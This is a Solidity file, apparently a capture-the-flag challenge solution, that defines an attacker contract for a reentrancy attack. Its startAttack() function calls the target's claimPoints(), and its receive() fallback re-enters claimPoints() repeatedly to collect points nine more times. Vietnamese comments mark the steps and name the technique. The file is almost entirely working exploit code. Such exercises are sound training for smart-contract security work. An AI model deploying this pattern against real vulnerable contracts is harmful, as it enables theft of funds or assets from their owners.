// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.20;
// import {Ownable} from "@openzeppelin/contracts/access/Ownable.sol";

// Uncomment this line to use console.log
// import "hardhat/console.sol";

interface IChallenge5 {
    function claimPoints() external;
    function mintFlag() external;
    function resetPoints() external;
}

contract Challenge5Solution {
    IChallenge5 public immutable target;
    uint256 public callCount;
    uint256 public constant POINTS_TO_MINT = 10;

    constructor(address _targetAddress) {
        target = IChallenge5(_targetAddress);
    }

    // Bước 1: Hàm bắt đầu cuộc tấn công
    function startAttack() external {
        callCount = 0;
        target.claimPoints();
    }

    // Bước 2: Hàm này sẽ được gọi lại liên tục bởi contract Challenge5
    receive() external payable {
        // Giới hạn số lần gọi lại để tránh hết gas
        if (callCount < POINTS_TO_MINT - 1) {
            callCount++;
            target.claimPoints(); // Gọi lại chính nó -> Re-entrancy
        }
    }
}